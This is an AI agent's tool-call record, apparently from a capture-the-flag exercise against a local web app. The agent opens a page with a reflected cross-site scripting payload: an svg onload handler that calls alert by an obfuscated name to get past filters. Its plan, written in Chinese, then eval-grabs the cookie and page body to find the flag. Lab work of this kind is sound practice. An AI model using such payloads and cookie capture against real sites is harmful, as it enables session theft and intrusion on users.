# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 导航超时即弹窗阻塞信号; 随后 press Enter 关闭对话框并 eval 抓取 cookie/body 找 flag","directly_call_tool_name":"use_browser","directly_call_tool_params":{"headless":"yes","op":"open","session":"ai-browser","timeout":10,"url":"http://127.0.0.1:32863/page?name=%3Csvg%20onload%3Ddocument.title%3D%27XSSDONE%27%3Bwindow%5B%27%5Cx61lert%27%5D%28%27XSS%27%29%3E"},"identifier":"browser_dialog_capture"}
```

